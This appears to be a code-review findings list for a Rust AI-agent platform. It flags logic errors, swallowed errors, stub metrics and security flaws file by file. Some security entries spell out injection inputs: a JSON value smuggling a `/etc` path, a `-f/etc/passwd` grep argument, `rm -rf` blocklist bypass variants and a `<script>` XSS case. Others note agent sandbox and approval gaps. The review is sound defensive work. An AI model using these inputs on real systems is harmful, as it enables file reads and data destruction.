- [153](src/autocontext/harness.rs:153) **security**: Tool names come straight from parsed LLM output (the prompt offers bash and write_file), and the scenario is the user's chat message (enhanced_agent tick), yet no allowlist or approval gate applies outside a gateway scope. The same side-effecting strategy is also re-executed by the analyst, then Integration validation…
- [259](src/autocontext/harness.rs:259) **security**: Placeholders are substituted into serialized JSON without escaping, so a context value like `x","path":"/etc` injects extra tool parameters. A value containing a quote that breaks the JSON silently falls back to the unresolved literal `{{query}}` params.

### `src/autocontext/mod.rs`

- [95](src/autocontext/mod.rs:95) **logic-error**: Nothing in the crate ever increments Playbook.failure_count, so success_rate() is exactly 1.0 for any playbook with success_count > 0. The 0.2 success_boost in find_playbooks therefore carries no signal.

### `src/autocontext/storage.rs`

- [4](src/autocontext/storage.rs:4) **misleading**: There is no fsync of the temp file or directory, playbooks and hints are two separate renames, and the fixed `.json.tmp` name races concurrent saves. The crash-safety claim is overstated.
- [232](src/autocontext/storage.rs:232) **logic-error**: Generation records are written under the 8 MiB KB cap but loaded under the 4 MiB MAX_GENERATION_JSON_BYTES cap, so a 4-8 MiB generation file is saved but skipped on load. If that file was the last one, generation_counter reuses its id and the next save_generation overwrites it.

### `src/autonomous_team.rs`

- [77](src/autonomous_team.rs:77) **security**: The size and regular-file check uses symlink_metadata, but read_to_string reopens by path, following symlinks, with no read bound. A swap between the calls bypasses both the symlink refusal and the 2 MiB cap.
- [364](src/autonomous_team.rs:364) **logic-error**: The "pr" anti-context is substring-matched, so HR's "review" keyword (and Support's "feedback" at line 380) is cancelled whenever any word contains "pr": process, product, improve, project, present, pricing.
- [562](src/autonomous_team.rs:562) **logic-error**: Keyword matching is raw substring matching: Designer's "ui" hits "build"/"guide"/"require", "ux" hits "linux", Legal's "ip" hits "ship"/"pipeline", Marketer's "ads" hits "loads", and CTO's "api" hits "capital". As a result, every "build" task gives Designer a full 0.4 keyword hit.
- [1532](src/autonomous_team.rs:1532) **logic-error**: ContentMetric is a timestamped observation (measured_at), yet all observations for a content_id are summed. If cumulative metrics are recorded more than once, views, clicks and conversions are double-counted; channel_performance_summary does the same.
- [1549](src/autonomous_team.rs:1549) **stub-or-fake**: The snapshot hardcodes cost_usd to 0, so the cac() served by GET /api/v1/campaigns/:id (team_api) is always 0.0 and looks like a real metric.
- [1560](src/autonomous_team.rs:1560) **stub-or-fake**: No production code pushes metrics_snapshots or content_ids, or calls record_metric; only tests do. In production campaign_snapshot always returns zeros and extract_dream_patterns never emits campaign or content patterns, so the documented 'Campaign Feedback Loop' is test-only.
- [1571](src/autonomous_team.rs:1571) **logic-error**: An unchanged CTR is reported as a decline with valence -1 and a ↓ arrow, which feeds a false negative signal to the dream advisor.

### `src/batch_runner.rs`

- [963](src/batch_runner.rs:963) **logic-error**: ||Δ|-π| equals π when the oscillator is in phase and 0 when it is anti-phase, so anti_factor is 1 for aligned agents and 0 for anti-aligned ones. The name and the 'preserve exploration' intent are inverted, so the curiosity boost goes to the synchronized agents.
- [2191](src/batch_runner.rs:2191) **magic-constant**: Whether a run models an adversarial or an honest peer depends on a hardcoded run index. Runs 0-4 always differ systematically from the others, which confounds the across-run aggregate statistics (a 5-run batch is all adversarial).

### `src/bin/conductord.rs`

- [217](src/bin/conductord.rs:217) **swallowed-error**: If /apply_action fails, the error is dropped, yet the response still reports the bid as `chosen` and GRPO rewards are still sent. The bids were already drained with mem::take, so the failed decision is lost without any trace.

### `src/bin/deep_test.rs`

- [246](src/bin/deep_test.rs:246) **logic-error**: add_curated_skill assigns ids like 'curated_NNN' and its return value is discarded, so 'custom_web_search' (also used at line 234) names no skill. record_usage just creates an orphan history entry, yet line 248 unconditionally reports a pass.

### `src/bin/hsm_a2a_adapter.rs`

- [199](src/bin/hsm_a2a_adapter.rs:199) **swallowed-error**: A corrupt or unreadable resume map silently becomes empty and is then overwritten on the next save, which drops every stored task-to-session mapping.
- [213](src/bin/hsm_a2a_adapter.rs:213) **security**: /rpc delegate_task spawns the Hermes CLI with a caller-supplied objective (and the default allowed_tools include shell) with no authentication at all. Any local process, or a remote one if --bind is widened, can drive an agent. The adapter is marked deprecated but is still a built bin target.
- [358](src/bin/hsm_a2a_adapter.rs:358) **logic-error**: HermesExec.resume_id only echoes the input (line 632), because no session id is parsed from Hermes output, and the `or_else(Some(..))` makes this condition always true. The task_id is stored as a Hermes session id, and the next delegation passes `--resume <task_id>`, a session Hermes never issued.

### `src/bin/hsm_autoreason.rs`

- [174](src/bin/hsm_autoreason.rs:174) **logic-error**: For a multi-dot output such as `results.v1.json`, the stem becomes `results.v1_0`, and with_extension then replaces the `v1_0` "extension" to give `results.json` for every job. Multi-job runs overwrite one another and never write the requested name.

### `src/bin/hsm_business_pack.rs`

- [160](src/bin/hsm_business_pack.rs:160) **logic-error**: find_contract silently falls back to the vertical match and then contracts[0] when the id is unknown. A typo in --contract therefore evaluates a different contract and can print "OK: all required onboarding gates satisfied" with exit 0; the binary never checks that selected.id matches the requested id.

### `src/bin/hsm_cc_orchestrate.rs`

- [143](src/bin/hsm_cc_orchestrate.rs:143) **logic-error**: Failure detection depends on the error text containing "draft". When no agent slots are configured, the orchestrator reports "no agent slots configured" with zero drafts, and the binary exits 0 with no output.

### `src/bin/hsm_console.rs`

- [167](src/bin/hsm_console.rs:167) **misleading**: The no-auth check uses `.all()` over HSM_COMPANY_API_ALLOW_NO_AUTH and HSM_COMPANY_OS_TEST_ALLOW_NO_AUTH, so setting only the variable this message names still refuses to start. The message should name both required variables.
- [330](src/bin/hsm_console.rs:330) **misleading**: This and the similar logs at lines 322, 350, 355, 360, 367, 373, 379, 399 and 410 say "started" unconditionally, even though each start_* returns None when disabled (for example HSM_AUTOMATION_WORKER or HSM_DAEMON_SCHEDULER=0). The log therefore shows a worker as started just after the worker logged itself disabled; o…

### `src/bin/hsm_creds.rs`

- [254](src/bin/hsm_creds.rs:254) **security**: Init only checks that the two entries match, so an empty passphrase is accepted. With stdin at EOF (for example `vault init </dev/null`, or cron), read_line returns "" twice and the vault is silently created with an empty passphrase.
- [507](src/bin/hsm_creds.rs:507) **misleading**: The default `verify` never checks the decrypted vault secret. It only checks whether an env var named after the credential is set in the current shell, then prints "Re-authentication recommended" and exits 1 when it is not. That contradicts the subcommand's "Verify credential validity before recommending re-auth" cont…
- [605](src/bin/hsm_creds.rs:605) **security**: The comment says it tries the terminal first, but the code only reads a line from stdin with echo on, so vault passphrases and `vault add NAME -` secrets are echoed to the screen. There is no TTY or no-echo path at all.

### `src/bin/hsm_daemon.rs`

- [113](src/bin/hsm_daemon.rs:113) **misleading**: No home-dir hash exists: the id is the hostname plus an optional HSM_DAEMON_DEVICE_SUFFIX. Two daemons on one machine with different agent_ref therefore register the same device_id, and each needs a credential bound to that shared id, contrary to the stated "registers distinctly".
- [363](src/bin/hsm_daemon.rs:363) **misleading**: Only tokio::signal::ctrl_c (SIGINT) is awaited. SIGTERM, which launchd, systemd and `kill` send, terminates the process without deregistering and leaves a stale registry row that the reclaimer must age out.
- [373](src/bin/hsm_daemon.rs:373) **logic-error**: HSM_DAEMON_HEARTBEAT_INTERVAL=0 parses successfully and yields Duration::ZERO, and tokio::time::interval panics on a zero period. The daemon crashes instead of rejecting the config.

### `src/bin/hsm_daemon_credential.rs`

- [126](src/bin/hsm_daemon_credential.rs:126) **logic-error**: Only `days <= 0` is rejected. A large --expires-days value makes chrono::Duration::days, or the DateTime addition, panic instead of returning a validation error.

### `src/bin/hsm_eval.rs`

- [177](src/bin/hsm_eval.rs:177) **logic-error**: With clap 4, a bool field with default_value_t = true uses ArgAction::SetTrue, so write_runs_index is always true: the flag can only set true, and the runs index cannot be disabled.
- [194](src/bin/hsm_eval.rs:194) **logic-error**: --limit truncates the task list before the --task-domain filter runs (line 205). So `--limit 5 --task-domain data_science` keeps the first 5 (software_engineering) tasks and then bails with "suite empty" instead of running 5 data_science tasks.
- [546](src/bin/hsm_eval.rs:546) **logic-error**: With --hsm-compaction-pairs-out, the paired metrics replace the HSM pass, so turns_hsm.jsonl, turns_baseline.jsonl, traces, memory_graph and calibration.json are never written, although the manifest still lists them. The paired collector also runs when --baseline-only is set, overriding that flag.
- [600](src/bin/hsm_eval.rs:600) **logic-error**: Baseline turns are only persisted inside the `!cli.baseline_only` HSM branch, so `--baseline-only --artifacts` writes no turns_baseline.jsonl, even though the manifest (line 717) always claims it exists.

### `src/bin/hsm_full_blend_gate.rs`

- [286](src/bin/hsm_full_blend_gate.rs:286) **logic-error**: The gate creates a throwaway tenant in the real Company OS DB, and cleanup only runs on the normal return path, so a panic or kill strands the tenant and its ingested memories. A cleanup failure is also returned via `?`, which discards `result` and hides the gate outcome.

### `src/bin/hsm_hil_eval.rs`

- [456](src/bin/hsm_hil_eval.rs:456) **logic-error**: The agent-chat and company-list calls (line 428) carry no Authorization bearer, but every /api/company/* route goes through require_company_api_transport, and hsm_console refuses to start without a bearer. Against any normally started server this eval therefore gets 401 on its first call.
- [468](src/bin/hsm_hil_eval.rs:468) **swallowed-error**: The side-by-side baseline drops answer_query's error slot and returns Ok(response), so a failed run is recorded without the "[ERROR: eval-runner failed" marker. The real task prompt is also passed as session history, with the literal "Answer the task." as user_prompt, so retrieval keys on that generic string.
- [564](src/bin/hsm_hil_eval.rs:564) **logic-error**: A broad question costs a turn but is skipped before `total_questions += 1`, so question_precision counts only the questions that passed the specificity gate. Noisy askers are therefore never penalized in precision.
- [628](src/bin/hsm_hil_eval.rs:628) **logic-error**: A task with no blockers where the agent correctly asks nothing gets precision 0.0 and recall 1.0, so ask_f1 = 0. Perfect no-ask behaviour is scored as total failure and drags ask_f1_mean down.

### `src/bin/hsm_longmemeval.rs`

- [231](src/bin/hsm_longmemeval.rs:231) **magic-constant** *(plausible)*: The marker list includes non-temporal, benchmark-specific tokens ("mass", "workshop", "holi", "washed", "pre-ordered", "tuesdays") that look tuned to particular LongMemEval questions. That overfits the evaluated harness to the test set and inflates reported temporal-reasoning scores.
- [286](src/bin/hsm_longmemeval.rs:286) **logic-error**: Markers are matched as raw substrings, so "may" (maybe), "mar" (market), "day" (today), "dec" (decide), "oct" (doctor) and "last" match almost every turn, and the "temporal" filter is effectively a no-op. The fact sheet is then just the first 28 user and 12 assistant turns, each printed twice (event and raw).
- [632](src/bin/hsm_longmemeval.rs:632) **swallowed-error**: A failed CoT answer call becomes "". With --with-verifier, that empty string is then judged UNSUPPORTED and emitted as "information is insufficient", so a provider error is recorded as a deliberate abstention.
- [757](src/bin/hsm_longmemeval.rs:757) **logic-error**: Baseline provider failures come back as Err, and `?` aborts the whole run on the first 429. The --max-attempts/--retry-sleep-secs loop, which only inspects in-band "[ERROR: HTTP 429" text, therefore never applies in baseline mode.
- [787](src/bin/hsm_longmemeval.rs:787) **swallowed-error**: Unless --stop-on-exhausted-retryable is set, an exhausted "[ERROR: ... HTTP 429" or empty completion is written as the prediction, scored in quick metrics, and treated as completed by --resume, so it is never retried.

### `src/bin/hsm_longmemeval_agent_chat.rs`

- [285](src/bin/hsm_longmemeval_agent_chat.rs:285) **logic-error**: Substring matching on markers like "mar", "may", "day", "last" and "first" ("summary" contains "mar") plus any 1-4 digit number flags almost every turn as temporal. As a result `take(28)` at line 308 keeps simply the earliest 28 user turns, and each line repeats the text twice (`event` plus the full untruncated `raw`).
- [605](src/bin/hsm_longmemeval_agent_chat.rs:605) **swallowed-error**: The eval-runner LLM error is discarded and `Ok(response)` is returned, so a failed side-by-side call is scored as a wrong answer. The `[ERROR: eval-runner failed]` fallback at line 899 is only reachable when `LlmClient::new` fails.

### `src/bin/hsm_memory_embed_backfill.rs`

- [126](src/bin/hsm_memory_embed_backfill.rs:126) **logic-error**: Rows are read from the base table, which includes rows past the retention boundary, but `store_embedding_vec` UPDATEs through the `company_memory_entries` view, which cannot reach those rows and does not check rows_affected. Expired rows are embedded, counted as `done`, and never written, and their text is sent to the…

### `src/bin/hsm_meta_harness.rs`

- [85](src/bin/hsm_meta_harness.rs:85) **misleading**: No seed is varied: `rep` only gates the rep==0 artifact writes, each repetition reruns the same config, and the baseline runs once. The reported stddev/ci95 therefore measures only LLM sampling noise on the HSM side, not a bootstrap.
- [95](src/bin/hsm_meta_harness.rs:95) **logic-error**: In clap 4, a `bool` field defaults to `ArgAction::SetTrue`, so with `default_value_t = true` the flag is always true and `--require-positive-ci=false` is rejected. The same applies to `write_runs_index` (line 69) and `include_default` (line 74), so none of the three can be turned off.

### `src/bin/hsm_native_eval.rs`

- [137](src/bin/hsm_native_eval.rs:137) **swallowed-error**: An HSM-variant LLM failure is dropped and scored as a wrong answer, while a baseline failure aborts the run via `?` (line 119). The asymmetry silently biases the baseline-vs-HSM comparison against HSM.

### `src/bin/hsm_otel_ledger_backfill.rs`

- [94](src/bin/hsm_otel_ledger_backfill.rs:94) **logic-error**: Keyset pagination advances on a non-unique timestamp and the query uses strict `> $1` with no id tiebreaker. Runs that share `projection_updated_at` with the 200th row of a page (for example, rows finished in one `now()` bulk update) are silently skipped.

### `src/bin/hsm_transcript_indexer.rs`

- [153](src/bin/hsm_transcript_indexer.rs:153) **logic-error**: The documented incremental mode filters on creation time, so a delegation created before `--since` and closed after the previous run is dropped and its `task_delegated_to_agent` fact keeps an open valid range forever. The SQLite write is an upsert, so later runs never correct it.

### `src/bin/hypergraphd.rs`

- [408](src/bin/hypergraphd.rs:408) **swallowed-error**: The world snapshot is written non-atomically (truncate then write) and both write and export errors are discarded. A crash mid-write leaves a corrupt file, which the startup fallback at line 158 then silently replaces with an empty world.

### `src/bin/integration_test.rs`

- [182](src/bin/integration_test.rs:182) **logic-error**: The gate counts total passes, and the calculator step always contributes one. When Ollama is reachable but no model works (passed = ollama + calculator = 2), the prediction test runs anyway, contradicting its "Skipping (Ollama or model unavailable)" branch; the `passed >= 4` gate at line 260 is similarly brittle.
- [211](src/bin/integration_test.rs:211) **concurrency** *(plausible)*: This mutates the process environment inside a multi-threaded tokio runtime while other threads may call getenv. That is a data race: it was made `unsafe` in edition 2024, and it only compiles here because the crate is edition 2021.

### `src/bin/investigate.rs`

- [341](src/bin/investigate.rs:341) **stub-or-fake**: The REPL `load <path>` command, advertised in help as "Load a dataset", prints a loading message and does nothing ("Would implement dataset loading").
- [590](src/bin/investigate.rs:590) **security**: The HTML export interpolates session.title, finding.title and finding.description (data- and LLM-derived) without HTML escaping. A finding containing <script> produces stored XSS in the exported report.

### `src/bin/kb_builder.rs`

- [19](src/bin/kb_builder.rs:19) **swallowed-error**: Existing knowledge-base files are overwritten with fixtures after only a WARN line. The generated registry itself says it should be kept up to date by an admin workflow, so re-running the tool destroys maintained data.
- [34](src/bin/kb_builder.rs:34) **stub-or-fake**: Fabricated clients, KPI "Current" values and compliance owners, stamped with today's date, are written into company-files/. src/personal/kb_manifest.rs loads those files as the agent's company knowledge base.

### `src/bin/ouroboros_gate.rs`

- [36](src/bin/ouroboros_gate.rs:36) **stub-or-fake**: The "simulated council confidence" is a CLI argument whose default of 0.70 already clears the 0.65 approval threshold. The computed council_plan is never consulted, so no council takes part in `approved`.
- [50](src/bin/ouroboros_gate.rs:50) **stub-or-fake**: The runtime SLO snapshot (coherence 0.72, stability 0.30, mean_trust 0.70) comes from CLI defaults set just above the RuntimeThresholds minimums (0.70/0.28/0.65). The SLO gate passes without measuring any runtime.

### `src/bin/personal_agent.rs`

- [400](src/bin/personal_agent.rs:400) **misleading**: The embedded console starts only the automation, TTSR and execution-controller workers. hsm_console also starts agent_chat_completion, wait_poller, daemon scheduler, OAuth refresh, replanner, reputation outbox and others, so console routes that depend on those workers stall despite the parity claim here and at lines 1…
- [463](src/bin/personal_agent.rs:463) **misleading**: With `--telegram` or `--discord` but no token env var, the token is None and Gateway::start starts nothing. The binary still prints "Gateway(s) started" (line 467) and "Telegram bot: active" (line 746).
- [492](src/bin/personal_agent.rs:492) **swallowed-error**: World-state save failures are discarded here and at lines 711 and 729, while the daemon banner prints "Auto-save: enabled". Persistence can fail indefinitely with no signal.
- [514](src/bin/personal_agent.rs:514) **security**: Without HSM_PRIMARY_COMPANY_ID, the heartbeat picks the oldest company in the whole database and writes signals, goals and DRIs into it, which is an arbitrary tenant choice on a multi-tenant DB. Query errors (and an unparsable HSM_PRIMARY_COMPANY_ID) are swallowed with .ok(), so the Postgres work silently stops.
- [582](src/bin/personal_agent.rs:582) **swallowed-error**: If evaluate_policy errors, the goal is neither removed nor marked requires_human, and it is synced to Postgres anyway. The policy gate fails open.
- [862](src/bin/personal_agent.rs:862) **stub-or-fake**: `hsmii chat` without --message is an empty branch: it does nothing, saves, and exits 0, although the comment says it is interactive mode.
- [1066](src/bin/personal_agent.rs:1066) **logic-error**: EmbeddedGraphStore::exists() and load/save_world use cwd-relative files (world_state.ladybug.bincode), not the resolved home. `--profile` isolation (line 55) therefore does not cover the world graph, and bootstrap/onboard/ingest/predict/status give different answers depending on the cwd; the TUI instead checks home/SO…
- [1314](src/bin/personal_agent.rs:1314) **logic-error**: splitn(3, ' ') makes parts[2] everything after the second space. A multi-word result such as "pred_1 revenue grew correct" gives "grew correct" and is recorded as wrong, as is any verdict other than exactly "correct" (e.g. "Correct.").
- [1317](src/bin/personal_agent.rs:1317) **misleading**: record_outcome silently does nothing for an unknown prediction id and swallows save errors. The command still prints "✅ Recorded outcome" for typos or nonexistent ids.
- [2074](src/bin/personal_agent.rs:2074) **copy-paste**: Selecting qwen3.5-35b-a3b sets the model to "qwen3.5-9b-q4km" while the message announces "Qwen 3.5 35B A3B". The value was not adapted from another arm.

### `src/bin/teamd.rs`

- [93](src/bin/teamd.rs:93) **swallowed-error**: If api_keys.json is unreadable or corrupt, teamd continues with an empty key store. The next registration's persist() overwrites api_keys.json with only the new key, which permanently locks out every existing tenant.
- [223](src/bin/teamd.rs:223) **swallowed-error**: There is no graceful shutdown or final usage flush. Usage/billing data buffered in UsageTracker (flushed only every flush_interval, default 300s) is lost on SIGTERM or Ctrl-C.

### `src/cass/context.rs`

- [107](src/cass/context.rs:107) **logic-error**: The containment check is backwards: skill ids are short ids like "gen_001" and goals are whole user messages, so the goal boost never fires (and an empty goal would always fire). The "recover"/"fix"/"optimize"/"cache" substring checks on the same ids at lines 115 and 122 are likewise dead.

### `src/cass/embedding.rs`

- [138](src/cass/embedding.rs:138) **stub-or-fake**: The CASS "semantic embeddings" are a placeholder that uses DefaultHasher bit patterns of whitespace-split words (the code says "This is a placeholder implementation"). The live personal agent (enhanced_agent process_with_skills) still ranks skills with it as if it were semantic retrieval.
- [153](src/cass/embedding.rs:153) **logic-error**: Only 64 distinct bits feed the 384 dimensions, so dimensions 64..383 are copies of the first 64. Every component is non-negative, which inflates cosine similarity between unrelated texts, and the 1/(i+1) weighting makes the first word dominate.

### `src/cass/semantic_graph.rs`

- [238](src/cass/semantic_graph.rs:238) **stub-or-fake**: find_path walks neighbours but never records them (`path` stays empty) and ignores the goal. It always returns Some with made-up 0.5 confidence and effectiveness, so CASS::find_composition_path claims a composition it never computes.
- [316](src/cass/semantic_graph.rs:316) **logic-error**: Similarity edges are undirected but stored once, with their direction set by HashMap iteration order, and PageRank treats them as directed. Centrality is therefore arbitrary and differs between runs; out_degree is also recomputed inside the inner loop (O(iter·N·E²)) on every add_skill.

### `src/coder_assistant/agent_loop.rs`

- [18](src/coder_assistant/agent_loop.rs:18) **misleading**: `tool_timeout_ms` and `enable_streaming` are never read anywhere; ToolExecutor::new() uses its own ToolContext default timeout. Setting them has no effect.
- [145](src/coder_assistant/agent_loop.rs:145) **security**: Each tag regex is run over the entire model response, so a `<bash><command>` snippet inside a `<write>` content body, an `<edit>` payload, or a quoted example in prose also becomes an executed bash call. Text meant as file content or explanation gets run as a command.
- [155](src/coder_assistant/agent_loop.rs:155) **logic-error**: Calls are collected pattern by pattern (all reads, then writes, edits, bash...), then the JSON calls, so execution order does not follow the order in the response. A response that writes a file and then reads it runs the read first and gets stale content.

### `src/coder_assistant/plugin_lifecycle.rs`

- [271](src/coder_assistant/plugin_lifecycle.rs:271) **security**: The host comes from `url.host_str()`, which returns IPv6 literals in brackets ("[::1]"). The parse fails and the `h == "::1"` check never matches, so the whole IPv6 branch is unreachable and loopback/ULA MCP endpoints pass the private-host block; IPv4-mapped v6, fe80:: and *.localhost also pass.

### `src/coder_assistant/session.rs`

- [284](src/coder_assistant/session.rs:284) **security**: The session JSON includes provider_config.api_key and is written in plaintext with default (umask) permissions and a non-atomic overwrite; the test at line 611 acknowledges the secret lives there. A crash mid-write also corrupts the file the code calls authoritative.

### `src/coder_assistant/streaming.rs`

- [104](src/coder_assistant/streaming.rs:104) **logic-error**: A token containing both tags ("<think>x</think>rest") returns early with in_thinking=true, so the close tag is never seen and all later content is misrouted as thinking. Text before "<think>" in the same token is discarded.
- [130](src/coder_assistant/streaming.rs:130) **misleading**: strip_thinking never strips thinking: Thinking events are emitted either way, and the flag only chooses whether post-</think> text is sent immediately or buffered. The name promises behaviour the code does not implement.

### `src/coder_assistant/tools.rs`

- [182](src/coder_assistant/tools.rs:182) **misleading**: CapabilityWasm is the mode that disables bash (line 496), while WorkspaceWrite (documented as 'file system only') is the mode that allows bash. The trust ladder in the doc comment is inverted relative to the actual enforcement.
- [576](src/coder_assistant/tools.rs:576) **stub-or-fake**: The runtime snapshot fed to evaluate_runtime_slos uses hardcoded defaults (coherence 0.72, stability 0.30, trust 0.70, confidence 0.70), each just above the RuntimeThresholds minimums (0.70/0.28/0.65/0.65). The SLO health check always passes unless someone sets env overrides, so it reports fabricated metrics as a live…
- [668](src/coder_assistant/tools.rs:668) **logic-error**: Any bash command containing the substring "release" (such as `cargo build --release` or reading RELEASE_NOTES) is classified as OuroActionKind::SelfModification. That escalates routine builds to the self-modification risk path.
- [936](src/coder_assistant/tools.rs:936) **concurrency**: The wasmtime Engine is process-wide and every store uses set_epoch_deadline(1). So one tool's timeout increments the shared epoch and traps every other wasm tool executing concurrently, not just the timed-out one.
- [998](src/coder_assistant/tools.rs:998) **misleading**: The flag named block_network_for_bash also blocks every MCP/HTTP tool provider endpoint. Because it defaults to true, and main.rs and AgentLoop use the default policy, plugin-registered MCP tools always fail with 'network egress is disabled for tool providers'.
- [1152](src/coder_assistant/tools.rs:1152) **security**: When sandbox-exec cannot apply its profile, the command is re-run with no sandbox at all (fail-open), on the unverified assumption that an outer sandbox exists. WorkspaceWrite bash then gets unrestricted writes and network, and this is only noted in the audit's native_enforcement string.
- [1272](src/coder_assistant/tools.rs:1272) **logic-error**: limit is an unbounded model-supplied u64. `start_idx + limit` overflows for a huge limit with offset > 1, panicking in debug or wrapping in release, where end_idx < start_idx and the slice at line 1274 panics.
- [1386](src/coder_assistant/tools.rs:1386) **security**: The substring blocklist blocks legitimate commands (`rm -rf /tmp/build` contains "rm -rf /"), while trivial variants (`rm -fr /`, `rm -rf /`, `rm -r -f ~`) pass. It is security theater that can mislead reviewers into thinking destructive commands are filtered.
- [1458](src/coder_assistant/tools.rs:1458) **concurrency**: grep (and find at line 1490) run blocking std::process::Command::output() inside async fns with no timeout. A large search blocks a tokio worker thread indefinitely, ignoring ToolContext.timeout_ms.
- [1459](src/coder_assistant/tools.rs:1459) **security**: The model-supplied pattern is passed as a positional argument with no `--` or `-e`, so a pattern beginning with '-' is parsed as an rg/grep option (for example `-f/etc/passwd` reads a file outside the workspace confinement, or `--files`). Legitimate searches for text like "-foo" also break.
- [1460](src/coder_assistant/tools.rs:1460) **logic-error**: The schema says path may be a 'Directory or file', but a file path is used as current_dir, so spawning fails. That spawn Err is treated as 'rg not installed' and falls back to grep, which fails the same way, so searching a single file never works and the error is misattributed.
- [1860](src/coder_assistant/tools.rs:1860) **security**: When an allowlist is configured, the sandbox profile emits `(allow network*)` for every host, so the allowlist is enforced only by the URL-token heuristic, which is trivially bypassed. The semantics also disagree: enforce_network_boundary treats an empty allowlist as allow-all, while the sandbox treats it as deny-all.
- [2055](src/coder_assistant/tools.rs:2055) **misleading**: blocks_secret_echo_and_records_audit tests the bash secret boundary and has nothing to do with wasm, yet it is gated on the wasm-tools feature. It does not run in default builds.

### `src/columnar_engine.rs`

- [29](src/columnar_engine.rs:29) **logic-error**: Property columns get an entry only for rows that have that property, so they are ragged. scan_equals then returns indices into the ragged vector that do not correspond to row indices (the same applies to relationship properties at line 39); the only live caller scans the dense 'labels' column.

### `src/communication/gossip.rs`

- [131](src/communication/gossip.rs:131) **logic-error**: A duplicate receipt marks the rumor Resolved but leaves it in hot_rumors. process_hot_rumors ignores status, so it keeps forwarding the rumor and may overwrite Resolved with Cold.
- [174](src/communication/gossip.rs:174) **logic-error**: Messages are marked Resolved after delivery, but the filter only excludes Expired. Every retrieve call re-delivers the same messages until they expire.
- [176](src/communication/gossip.rs:176) **logic-error**: retrieve treats ttl as seconds, while tick (line 326) treats it as minutes (`ttl * 60`), and the field is otherwise a hop-style count (10). The expiry semantics are inconsistent by a factor of 60.
- [239](src/communication/gossip.rs:239) **logic-error**: The comment says 'Remove from hot if now cold', but every processed rumor is removed unconditionally, including ones just forwarded that were never demoted. They stay status Hot but sit in neither list, so forward_count never reaches the demotion threshold and they are never re-forwarded.

### `src/communication/swarm.rs`

- [205](src/communication/swarm.rs:205) **copy-paste**: cohesion sums neighbors within cohesion_radius (20) but divides by neighbor_count, which counts neighbors within alignment_radius (10), so the centroid is wrong. When all neighbors are 10-20 away, neighbor_count is 0 and a raw position sum is returned as the force.

### `src/company_os/admission_control.rs`

- [385](src/company_os/admission_control.rs:385) **magic-constant**: If agent_ref is omitted, everything is evaluated against a hard-coded agent named "codex". In a company without that agent, rank_ready_tasks returns nothing and every task reads as blocked/not_currently_recommended.
- [389](src/company_os/admission_control.rs:389) **logic-error**: Recommendations are capped at 50 (MAX_RECOMMENDATIONS), but the task list defaults to 100 rows (the console's default) and allows up to 200. Any open task ranked below 50th falls through to ("blocked","not_currently_recommended") even when it is fully ready.
- [516](src/company_os/admission_control.rs:516) **misleading**: executableNow is the raw count of "ready" rows and is not capped by policy.executable_slots(). With max_concurrent_runs=2 and ten ready tasks it reports 10, while policy_preview defines the same field as min(slots, claimable).
- [558](src/company_os/admission_control.rs:558) **concurrency**: The "before" snapshot and the impact preview are read on the pool before the transaction takes the authority lock. Two concurrent confirmations can then both record the policy that existed before the first one as "before" in their governance receipts, so the receipt can misstate what was replaced.
- [657](src/company_os/admission_control.rs:657) **misleading**: resolve_admin_principal_tx always returns Some(auth) (principal_token or root_transport_recovery), so the "external" branch can never run. Even unauthenticated recovery actions based on a claimed name are stamped origin='system', a value that other ledger lookups treat as trusted. The same line is copied at 1351 and 1…
- [1124](src/company_os/admission_control.rs:1124) **misleading**: When no token header is sent and no admin tokens exist, resolve_admin_principal_tx returns the caller's own claimed actor string, redacted, with auth_mode root_transport_recovery. In that regime the admin check runs against a claimed name, which contradicts this comment.

### `src/company_os/adoption_packets.rs`

- [136](src/company_os/adoption_packets.rs:136) **misleading**: Neither validate nor render_markdown redacts or rejects credentials, and next_prompt is copied into the output verbatim as an instruction. The guarantee in this comment is not enforced anywhere.

### `src/company_os/agent_channel.rs`

- [217](src/company_os/agent_channel.rs:217) **security**: The signed payload leaves out attachment_refs, the task/run/bead scope and deliver_at, even though the author knows all of them at signing time, which contradicts the rationale in the doc comment. Those fields of a "verified" signed message are unauthenticated, and whoever relays the send can change them.
- [1284](src/company_os/agent_channel.rs:1284) **logic-error**: The pending count is every un-acked, non-hidden message in the channel's whole history, with no age bound and including not-yet-due messages that readers cannot see in order to ack. A broadcast or task_thread channel with no designated ackers, or one filled with far-future `deliver_at` sends (which have no upper bound…
- [1676](src/company_os/agent_channel.rs:1676) **logic-error**: `through_seq` has no upper bound against the channel's next_seq, and the cursor can only move forward. One bad value (such as i64::MAX) permanently fixes the principal's cursor past every future message, and admission_control's `GREATEST(head_sequence - delivered_through, 0)` then reports zero delivery lag for that pr…
- [1831](src/company_os/agent_channel.rs:1831) **logic-error**: Overdue age is measured from created_at, not deliver_at. A delayed message that becomes visible after the `older_than` window is reported as an overdue ack the moment it is delivered, before any reader could have seen it.
- [2128](src/company_os/agent_channel.rs:2128) **logic-error**: The GET handlers (channels, messages, overdue, presence) go through the stamping `resolve_principal_tx`, so every poll updates `last_used_at` and, through the principal-token update trigger, appends an immutable authority event. `resolve_principal_read_only_tx` exists precisely for read lanes.
- [2712](src/company_os/agent_channel.rs:2712) **logic-error**: In chrono 0.4.43, `TimeDelta::seconds` panics above i64::MAX/1000 and `DateTime - TimeDelta` panics on overflow. A GET with `older_than_secs=10000000000000` therefore panics the handler, since the value is only floored and never capped.

### `src/company_os/agent_chat_completion.rs`

- [189](src/company_os/agent_chat_completion.rs:189) **logic-error**: This is the only production caller of background-job orphan reconciliation, and it sits inside the AgentChat completion sweep, which the module doc does not mention. Its error is propagated with `?` before any tool completion is delivered, so one company's reconcile failure stops AgentChat continuations for every tena…

### `src/company_os/agent_chat_continuation.rs`

- [210](src/company_os/agent_chat_continuation.rs:210) **concurrency**: `prepare` calls this while it already holds `agent_runs ... FOR UPDATE` on the source run, so it takes the company-wide authority advisory lock after a row lock. HTTP handlers take the same lock before any row lock, so this order is the reverse and can deadlock (Postgres would abort one side), and it holds the run row…

### `src/company_os/agent_chat_skill_routing.rs`

- [491](src/company_os/agent_chat_skill_routing.rs:491) **logic-error**: In openjev mode the selector sets `abstained=true` and loads nothing when the judge's chosen skill has probability <= none_probability, but judge_choice still holds that skill id. The Decision Episode therefore records a recommendation and Automated resolution for a skill that was never loaded, and attributes the term…

### `src/company_os/agent_file_leases.rs`

- [522](src/company_os/agent_file_leases.rs:522) **concurrency**: renew takes the lease row lock (SELECT ... FOR UPDATE) before the per-path advisory lock, while acquire/acquire_rename take the advisory lock first and then row-lock expired rows in reap_expired. A renew racing an acquire at the TTL boundary is a real deadlock: each transaction's now() judges expiry differently, so on…

